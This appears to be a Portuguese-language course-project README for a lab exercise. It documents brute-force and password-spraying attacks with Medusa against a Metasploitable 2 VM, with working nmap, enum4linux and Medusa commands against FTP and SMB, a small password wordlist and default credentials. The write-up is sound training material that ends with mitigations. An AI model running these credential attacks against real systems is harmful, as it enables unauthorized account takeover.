# 🔐 Projeto DIO — Ataque Brute Force com Medusa e Kali Linux

## 📌 Descrição

Este projeto foi desenvolvido como parte do desafio da DIO com foco em testes de segurança ofensiva utilizando o Kali Linux e a ferramenta Medusa em um ambiente controlado.

O objetivo foi simular ataques de força bruta em diferentes serviços vulneráveis, entendendo tanto o funcionamento dos ataques quanto as medidas de mitigação e defesa.

⚠️ Todos os testes foram realizados em laboratório local e autorizado, utilizando máquinas virtuais vulneráveis para fins educacionais.

---

# 🎯 Objetivos do Projeto

- Compreender ataques de força bruta
- Utilizar o Medusa em diferentes cenários
- Simular ataques em FTP, SMB e formulários Web
- Praticar enumeração de usuários
- Documentar processos técnicos
- Aplicar conceitos básicos de cibersegurança ofensiva
- Utilizar GitHub como portfólio técnico

---

# 🖥️ Ambiente Utilizado

## Máquinas Virtuais

| Máquina | Sistema |
|---|---|
| Atacante | Kali Linux |
| Alvo | Metasploitable 2 |

## Virtualização

- VirtualBox
- Rede Host-Only

---

# 🌐 Configuração da Rede

As duas máquinas foram configuradas em modo **Host-Only Adapter** para permitir comunicação isolada do ambiente externo.

## Verificando IP da máquina alvo

No Metasploitable 2:

```bash
ifconfig
```

IP encontrado:

```bash
192.168.56.101
```

---

# 🛠️ Ferramentas Utilizadas

- Kali Linux
- Medusa
- Nmap
- FTP
- SMB
- DVWA
- VirtualBox

---

# 🔎 Enumeração de Serviços

Antes dos ataques foi realizado um scan com Nmap.

## Scan de portas

```bash
nmap -sV 192.168.56.101
```

### Serviços encontrados

- FTP (21)
- SSH (22)
- SMB (139/445)
- HTTP (80)

---

# 🔐 Ataque Brute Force em FTP

## Objetivo

Realizar força bruta no serviço FTP utilizando o Medusa.

## Wordlist utilizada

Arquivo:

```txt
wordlist.txt
```

Conteúdo:

```txt
123456
admin
password
msfadmin
root
```

## Comando utilizado

```bash
medusa -h 192.168.56.101 -u msfadmin -P wordlist.txt -M ftp
```

## Resultado

O Medusa encontrou a senha correta:

```txt
Login: msfadmin
Password: msfadmin
```

## Validação do acesso

```bash
ftp 192.168.56.101
```

Login realizado com sucesso.

---

# 🌐 Ataque em Formulário Web — DVWA

## Objetivo

Simular tentativas automatizadas de login em aplicação vulnerável.

## Acesso ao DVWA

```txt
http://192.168.56.101/dvwa
```

## Credenciais padrão

```txt
admin : password
```

## Tentativa de automação

Foi realizado estudo do formulário HTML utilizando o navegador e ferramentas de inspeção.

Exemplo de estrutura observada:

```html
<input type="text" name="username">
<input type="password" name="password">
```

## Observações

O DVWA demonstra como aplicações sem proteção adequada podem sofrer ataques automatizados.

---

# 💻 Password Spraying em SMB

## Objetivo

Testar múltiplos usuários utilizando uma senha comum.

## Enumeração de usuários

Utilizando enum4linux:

```bash
enum4linux 192.168.56.101
```

Usuários encontrados:

```txt
msfadmin
user
service
postgres
```

## Senha utilizada

```txt
password123
```

## Comando Medusa

```bash
medusa -h 192.168.56.101 -U users.txt -p password123 -M smbnt
```

## Resultado

Foi possível identificar contas vulneráveis utilizando senha fraca.

---

# 🛡️ Medidas de Mitigação

## Recomendações

- Utilizar senhas fortes
- Implementar MFA
- Limitar tentativas de login
- Bloquear contas após falhas consecutivas
- Monitorar logs de autenticação
- Desabilitar serviços desnecessários
- Utilizar políticas de senha
- Aplicar CAPTCHA em aplicações web

---

# 📚 Aprendizados

Durante este desafio foi possível compreender:

- Como ataques de força bruta funcionam
- A importância da enumeração
- Vulnerabilidades causadas por senhas fracas
- Como ferramentas ofensivas operam
- A importância da segurança defensiva

Além disso, o projeto ajudou no desenvolvimento da documentação técnica e organização de laboratório virtual.

---

# 📂 Estrutura do Repositório

```txt
📁 projeto-medusa-dio
 ┣ 📁 images
 ┣ 📄 README.md
 ┣ 📄 wordlist.txt
 ┣ 📄 users.txt
```

---

# 📸 Evidências

Adicionar capturas de tela em:

```txt
/images
```

Sugestões:

- Configuração da rede
- Scan do Nmap
- Execução do Medusa
- Login FTP
- Enumeração SMB
- DVWA

---

# ⚠️ Aviso Ético

Este projeto possui finalidade exclusivamente educacional.

Todos os testes foram realizados em ambiente controlado e autorizado.

Nunca execute testes de força bruta contra sistemas sem autorização.

---

# 👨‍💻 Autor

Projeto desenvolvido para fins de estudo em Cibersegurança e Segurança Ofensiva.

---

# 🚀 Conclusão

O laboratório permitiu aplicar conceitos práticos de brute force, enumeração e auditoria de autenticação em um ambiente seguro.

A experiência reforçou a importância de boas práticas de segurança e do monitoramento contínuo de sistemas.